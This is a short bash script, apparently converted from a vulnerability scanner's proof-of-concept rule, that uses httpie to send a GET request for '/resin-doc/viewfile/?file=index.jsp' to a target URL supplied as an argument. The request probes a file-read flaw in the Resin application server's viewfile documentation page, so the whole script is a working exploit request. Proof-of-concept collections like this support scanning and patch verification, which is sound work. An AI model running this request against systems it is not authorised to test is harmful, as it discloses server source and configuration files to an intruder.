#!/bin/bash
# Converted from pocs\resin-viewfile-fileread.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/resin-doc/viewfile/?file=index.jsp"
